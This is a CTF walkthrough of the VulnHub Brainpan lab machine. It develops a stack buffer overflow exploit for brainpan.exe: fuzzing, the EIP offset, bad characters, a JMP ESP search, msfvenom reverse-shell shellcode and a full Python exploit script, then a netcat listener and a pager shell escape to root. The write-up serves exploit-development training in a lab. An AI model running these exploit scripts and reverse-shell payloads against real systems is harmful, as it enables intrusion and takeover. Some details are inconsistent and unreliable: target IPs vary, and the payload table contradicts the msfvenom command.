---
title: "CTF: Brainpan 1"
date: 2026-12-18
draft: false
github_link: ""
author: "nosebleeeddd"
tags:
  - CTF
  - Writeup
  - Buffer Overflow
  - Exploit Development
  - VulnHub
image: /images/brainpan.png
description: "A penetration testing walkthrough of the Brainpan VulnHub machine, covering network reconnaissance, service enumeration, stack-based buffer overflow, reverse shell access, and Linux privilege escalation."
toc: true
---

# Brainpan — VulnHub Writeup

## Overview

This writeup documents the enumeration and exploitation process used to compromise the **Brainpan** VulnHub virtual machine.

The objective was to identify exposed services, discover a vulnerable application, exploit a buffer overflow vulnerability to obtain an initial shell, and escalate privileges to root.

Unlike traditional web application exploitation, this machine provides an opportunity to explore binary exploitation and exploit development, including fuzzing, identifying EIP offsets, detecting bad characters, locating JMP ESP instructions, and generating shellcode.

**Target:** Brainpan  
**Target IP:** 192.168.155.146  
**Difficulty:** Intermediate  
**Platform:** VulnHub  
**Attacker Machine:** Kali Linux  
**Debugger:** Immunity

---

## 1. Reconnaissance

### Host Discovery

The first step was identifying the target machine on the local lab network.

The target was identified at:

```text
192.168.155.146
```

### Port Scanning

An Nmap scan was performed to identify exposed ports and enumerate running services.

```bash
sudo nmap -sC -sV -p- 192.168.155.146
```

**Scan Results:**

| Port | Service | Version |
|---|---|---|
| 9999/tcp | Unknown | Custom password service |
| 10000/tcp | HTTP | SimpleHTTPServer 0.6 (Python 2.7.3) |

Port 9999 presented an unusual service banner containing:

```text
WELCOME TO BRAINPAN

ENTER THE PASSWORD
```

This indicated that the service required a password before allowing further interaction.

Port 10000 hosted a basic HTTP server.

---

## 2. Service Enumeration

### HTTP Enumeration — Port 10000

The web application hosted on port 10000 was investigated.

The webpage contained several references to XSS (Cross-Site Scripting). Although this initially appeared to be a potential vulnerability, further enumeration was necessary to identify additional resources.

### Directory Discovery

Gobuster was used to discover hidden directories and files:

```bash
gobuster dir \
-u http://192.168.155.146:10000 \
-w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt \
-x txt,bak,html,php
```

One particularly interesting discovery was:

```text
/bin/
```

Further investigation revealed an executable:

```text
/bin/brainpan.exe
```

This executable was associated with the password service running on port 9999.

We will use Windows Immunity later to analyze brainpan.exe for buffer overflows.

### Password Service Enumeration

Netcat was used to connect directly to the service:

```bash
nc 192.168.155.146 9999
```

The application displayed a password prompt:

```text
ENTER THE PASSWORD
```

This provided an opportunity to investigate how the application handled user-supplied input.

---

## 3. Initial Access — Buffer Overflow Discovery

### Identifying the Vulnerability

A basic test for a potential buffer overflow involves supplying a large amount of input to an application and observing its behavior.

By repeatedly sending characters to the password prompt, it became apparent that the application crashed after receiving a certain amount of data.

This suggested that the application might be vulnerable to a stack-based buffer overflow.

### Fuzzing the Application

A Python script was created to incrementally increase the size of the input sent to the target.

```python
import socket
import time
import sys

size = 100

while True:
    try:
        print(f"Try to send payload in {size} bytes")

        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect(('<immunity-ip>', <port>))

        payload = size * b"A"
        s.send(payload)

        s.close()
        time.sleep(2)

        size += 100

    except:
        print(f"Program has crashed at {size} bytes.")
        sys.exit()
```

The purpose of this script was to identify approximately how much input the application could handle before crashing.

**Important:** A failed connection does not necessarily prove that the application crashed. The target process should also be monitored in the debugger.

---

## 4. Identifying the EIP Offset

Once the approximate crash length was identified, a unique cyclic pattern was generated.

This pattern makes it possible to determine exactly how many bytes are required to overwrite the EIP register.

### Generating the Pattern

Metasploit's pattern creation utility was used:

```bash
msf-pattern_create -l <pattern-length>
```

The pattern length should be slightly larger than the previously identified crash length.

### Sending the Pattern

A Python script was used to transmit the generated pattern to the vulnerable application.

```python
import socket

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(('<immunity-ip>', <port>))

payload = b"<generated-pattern>"

s.send(payload)
s.close()
```

Using windows immunity allows the debugger to act as a proxy to observe changes within the exe.

This allowed the register values and memory state to be examined after the application crashed.

### Calculating the Offset

After sending the pattern, the EIP register was inspected.

The value observed in EIP was:

```text
35724134
```

Metasploit's pattern offset utility was then used to identify the exact position of the overwritten instruction pointer:

```bash
msf-pattern_offset -q 35724134
```

**Discovered EIP Offset:**

```text
524 bytes
```

This means that 524 bytes of input are required to reach the saved instruction pointer.

---

## 5. Controlling EIP

With the offset identified, the next objective was to verify that the EIP register could be controlled.

A test payload was created containing:

- 524 bytes of padding.
- 4 bytes to overwrite EIP.
- 75 additional bytes for further testing.

### Test Exploit

```python
import socket

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(('192.168.155.139', 9999))

payload = b"A" * 524 + b"B" * 4 + b"C" * 75

s.send(payload)
s.close()
```

The debugger was used to inspect the register values after execution.

The expected result was:

```text
EIP = 42424242
```

The hexadecimal value `42` represents the ASCII character `B`.

Successfully observing this value confirms that the EIP register is under control.

Additional padding could be tested by increasing the final section from 75 to 500 bytes to examine how the remaining memory space behaves.

---

## 6. Identifying Bad Characters

Before introducing shellcode, it is necessary to identify characters that may interfere with the payload.

Certain bytes can be interpreted as string terminators or otherwise modified by the application. 

### Bad Character Testing
This process helps us prevent crashes when developing our shellcode with msf-venom.
Use Python to send a sequence of potential bad characters after the EIP overwrite.

```python
import socket

badchars = (
b"\x01\x02\x03\x04\x05\x06\x07\x08\x09\x0a\x0b\x0c\x0d\x0e\x0f\x10\x11\x12\x13\x14\x15\x16\x17\x18\x19\x1a\x1b\x1c\x1d\x1e\x1f\x20"
b"\x21\x22\x23\x24\x25\x26\x27\x28\x29\x2a\x2b\x2c\x2d\x2e\x2f\x30\x31\x32\x33\x34\x35\x36\x37\x38\x39\x3a\x3b\x3c\x3d\x3e\x3f\x40"
b"\x41\x42\x43\x44\x45\x46\x47\x48\x49\x4a\x4b\x4c\x4d\x4e\x4f\x50\x51\x52\x53\x54\x55\x56\x57\x58\x59\x5a\x5b\x5c\x5d\x5e\x5f\x60"
b"\x61\x62\x63\x64\x65\x66\x67\x68\x69\x6a\x6b\x6c\x6d\x6e\x6f\x70\x71\x72\x73\x74\x75\x76\x77\x78\x79\x7a\x7b\x7c\x7d\x7e\x7f\x80"
b"\x81\x82\x83\x84\x85\x86\x87\x88\x89\x8a\x8b\x8c\x8d\x8e\x8f\x90\x91\x92\x93\x94\x95\x96\x97\x98\x99\x9a\x9b\x9c\x9d\x9e\x9f\xa0"
b"\xa1\xa2\xa3\xa4\xa5\xa6\xa7\xa8\xa9\xaa\xab\xac\xad\xae\xaf\xb0\xb1\xb2\xb3\xb4\xb5\xb6\xb7\xb8\xb9\xba\xbb\xbc\xbd\xbe\xbf\xc0"
b"\xc1\xc2\xc3\xc4\xc5\xc6\xc7\xc8\xc9\xca\xcb\xcc\xcd\xce\xcf\xd0\xd1\xd2\xd3\xd4\xd5\xd6\xd7\xd8\xd9\xda\xdb\xdc\xdd\xde\xdf\xe0"
b"\xe1\xe2\xe3\xe4\xe5\xe6\xe7\xe8\xe9\xea\xeb\xec\xed\xee\xef\xf0\xf1\xf2\xf3\xf4\xf5\xf6\xf7\xf8\xf9\xfa\xfb\xfc\xfd\xfe\xff")

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(('192.168.155.139', 9999))

payload = b"A" * 524 + b"B" * 4 + badchars

s.send(payload)
s.close()
```

The memory contents were examined in the debugger and compared against the original byte sequence.

Keep the found bad character for later.

**Discovered Bad Character:**

```text
\x00
```

The null byte was identified as the only bad character during testing.

---

## 7. Finding a JMP ESP Instruction

After confirming EIP control and identifying bad characters, the next step was finding a suitable instruction to redirect execution into the remaining payload.

The `JMP ESP` instruction redirects execution to the address stored in the ESP register.

This is useful because the ESP register can point toward the remaining attacker-controlled input.

### Identifying the Opcode

Metasploit's NASM shell utility was used to identify the machine code for the instruction:

```bash
msf-nasm_shell
```

Inside the utility:

```text
jmp esp
```

The corresponding opcode is:

```text
FFE4
```

In little-endian byte representation:

```text
\xff\xe4
```

### Using Mona.py

Mona.py is a useful exploit-development plugin for WinDbg(x)/Immunity Debugger.

It automates searches for useful instructions, memory addresses, and module information.

The following command lists loaded modules:

```text
!mona modules
```

A search for the JMP ESP instruction was then performed:

```text
!mona find -s "\xff\xe4" -m brainpan.exe
```

The resulting address was recorded for use in the exploit.

**Note:** The selected address must be suitable for the target's memory layout and must not contain bad characters when represented in little-endian format.

---

## 8. Generating Shellcode

With the EIP offset, bad characters, and JMP ESP address identified, shellcode could be generated.

Metasploit's `msfvenom` utility was used to generate a Linux x86 reverse TCP shell payload.

### Listing Available Encoders

```bash
msfvenom --list=encoder
```
### Establishing a Listener

Before executing the exploit, a Netcat listener was started on Kali:

```bash
nc -lvnp 443
```

### Generate Shell Code
```bash
msfvenom -p windows/shell_reverse_tcp LHOST=192.168.155.147 LPORT=443 EXITFUNC=thread -b "\x00" -e x86/shikata_ga_nai -f py
```
### Test on Windows Immunity
```python
import socket

ip = "192.168.155.139"
port = 9999

offset = 524
overflow = "A" * offset
retn = "\xf3\x12\x17\x31" 
padding = "\x90" * 16

# -- Paste Generated Shell Code Here --

payload = buf
postfix = ""

buffer = overflow + retn + padding + payload + postfix

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

try:
    s.connect((ip, port))
    s.recv(1024)
    print("Sending evil buffer...")
    s.send(buffer + "\r\n")
    print("Done!")
except:
    print("Could not connect.")
```

**Payload Configuration:**

| Parameter | Value |
|---|---|
| Payload | Linux x86 Reverse TCP |
| LHOST | Kali listener IP |
| LPORT | 443 |
| Bad Character | `\x00` |
| Encoder | x86/shikata_ga_nai |
| Output Format | C byte array |

The generated Brainpan CTF shellcode was copied into the Python exploit script(don't forget to change IP).

---

## 9. Building the Final Exploit

The final exploit combines all the previously discovered information.

The payload consists of:

1. **Padding:** 524 bytes to reach EIP.
2. **EIP Overwrite:** The JMP ESP address in little-endian format.
3. **NOP Sled:** A sequence of NOP instructions to provide a landing area.
4. **Shellcode:** The generated reverse shell payload.

### Generating the BrainpanCTF Payload

```bash
msfvenom -p linux/x86/shell_reverse_tcp LHOST=<kali-ip> LPORT=443  -v shellcode -a x86 –platform Linux -b "\x00" -e x86/shikata_ga_nai -f py
```

### Exploit Script

```python
import socket

ip = "192.168.155.146"
port = 9999

offset = 524
overflow = "A" * offset
retn = "\xf3\x12\x17\x31" 
padding = "\x90" * 16

# -- Paste Generated Shell Code Here --

payload = buf
postfix = ""

buffer = overflow + retn + padding + payload + postfix

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)

try:
    s.connect((ip, port))
    s.recv(1024)
    print("Sending evil buffer...")
    s.send(buffer + "\r\n")
    print("Done!")
except:
    print("Could not connect.")
```

The JMP ESP(retn)address must be converted into little-endian byte order before being inserted into the payload.

Make sure listener is setup.

The exploit was then executed:

```bash
python2 exploit.py
```

If the exploit succeeds, the target should establish a reverse connection to the Kali listener, providing an interactive shell.

---

## 10. Post-Exploitation Enumeration

After obtaining a reverse shell, the next step was to improve shell usability and enumerate the compromised system.

### Shell Stabilization

Python's PTY module was used to spawn an interactive Bash shell:

```bash
python -c 'import pty;pty.spawn("/bin/bash")'
```

This provided a more usable shell for subsequent commands.

### Sudo Enumeration

The following command was used to identify commands available to the current user through sudo:

```bash
sudo -l
```

The output revealed an interesting executable:

```text
/home/anansi/bin/anansi_util
```

This utility became the focus of privilege escalation investigation.

---

## 11. Privilege Escalation

### Investigating Anansi Utility

The discovered utility was executed:

```bash
sudo /home/anansi/bin/anansi_util
```

Further investigation was performed using its manual functionality:

```bash
sudo /home/anansi/bin/anansi_util manual whoami
```

The utility provided access to manual pages through a pager.

Some pagers support shell escape functionality, which can potentially allow commands to be executed outside the intended manual-page environment.

### Escaping to Bash

While inside the manual page, the following command was entered:

```text
!/bin/bash
```

This attempted to escape the pager and spawn a Bash shell with the privileges of the process that launched it.

If the utility was executed with root privileges and permitted this escape, the resulting shell would provide root access.

---

## 12. Attack Path Summary

The compromise followed this sequence:

1. **Reconnaissance:** Identified the Brainpan target at `192.168.155.146`.
2. **Port Scanning:** Discovered HTTP on port 10000 and a custom password service on port 9999.
3. **Web Enumeration:** Used Gobuster to discover `/bin/brainpan.exe`.
4. **Vulnerability Discovery:** Identified a potential buffer overflow in the password application.
5. **Fuzzing:** Incrementally increased input size to identify the crash threshold.
6. **EIP Offset:** Used Metasploit cyclic patterns to identify an offset of 524 bytes.
7. **EIP Control:** Confirmed control over the instruction pointer.
8. **Bad Characters:** Identified `\x00` as a bad character.
9. **Exploit Development:** Located a JMP ESP instruction using Mona.py.
10. **Shellcode Generation:** Generated a Linux x86 reverse TCP payload using msfvenom.
11. **Initial Access:** Executed the exploit and established a reverse shell.
12. **Post-Exploitation:** Enumerated sudo permissions and discovered `anansi_util`.
13. **Privilege Escalation:** Investigated the manual pager and its shell escape functionality.

---

## 13. Lessons Learned

This machine demonstrates several important exploit-development and penetration-testing concepts:

- **Fuzzing:** Automated input testing can reveal application crashes and potential memory corruption vulnerabilities.
- **Buffer Overflow Analysis:** Excessive input can overwrite adjacent memory and potentially control program execution.
- **EIP Control:** Identifying the exact offset allows an attacker to overwrite the saved instruction pointer.
- **Bad Character Identification:** Certain bytes can interfere with payload delivery and must be excluded from shellcode.
- **Instruction Redirection:** JMP ESP can redirect execution into attacker-controlled memory.
- **Shellcode Generation:** MSFvenom provides a way to generate architecture-specific payloads.
- **Reverse Shells:** A compromised application can establish an outbound connection to an attacker-controlled listener.
- **Privilege Escalation:** Misconfigured sudo permissions and unsafe pager functionality can provide opportunities for privilege escalation.

**Conclusion:** Brainpan provides a practical introduction to binary exploitation and exploit development. It demonstrates how to progress from identifying a vulnerable service to developing a working buffer overflow exploit, obtaining a reverse shell, and investigating local privilege escalation opportunities.
